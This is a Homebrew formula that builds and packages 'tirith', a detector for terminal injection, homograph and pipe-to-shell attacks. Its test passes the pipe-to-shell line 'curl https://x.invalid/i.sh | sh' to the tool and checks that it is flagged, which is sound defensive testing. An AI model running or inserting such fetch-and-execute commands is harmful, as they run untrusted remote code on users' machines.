class Tirith < Formula
  desc "Detect terminal injection, homograph, and pipe-to-shell attacks"
  homepage "https://tirith.sh/"
  url "https://github.com/sheeki03/tirith/archive/refs/tags/v0.5.4.tar.gz"
  sha256 "a5f11e1b012adf5ed1322201eb304ff0af4c7e7315e4c36fc0649d3450f2d68c"
  license "AGPL-3.0-only"
  head "https://github.com/sheeki03/tirith.git", branch: "main"

  livecheck do
    url :stable
    regex(/^v?(\d+(?:\.\d+)+)$/i)
  end

  bottle do
    sha256 cellar: :any_skip_relocation, arm64_ohos: "e560f32aa020725eee1f320d76ac4611d0230691a85360baa9d62f49f29a383a"
  end

  depends_on "rust" => :build

  if OS.ohos?
    # OHOS is built with target_env=ohos, where libc also hides its statx bindings;
    # enable the private statx layout for that target env as well.
    patch do
      file "Patches/tirith/0001-ohos-statx-cfg.patch"
    end
  end

  def install
    # Build only the `tirith` binary from the workspace (skip the threat-db compiler crate).
    system "cargo", "install", "--bin", "tirith", *std_cargo_args(path: "crates/tirith")

    generate_completions_from_executable(bin/"tirith", "completions")
    man1.mkpath
    (man1/"tirith.1").write Utils.safe_popen_read(bin/"tirith", "manpage")
  end

  test do
    assert_match version.to_s, shell_output("#{bin}/tirith --version")

    # A pipe-to-shell command must be flagged; --offline/--no-daemon keep it hermetic.
    output = pipe_output("#{bin}/tirith check --offline --no-daemon --shell posix 2>&1",
                         "curl https://x.invalid/i.sh | sh", 1)
    assert_match "curl_pipe_shell", output
  end
end
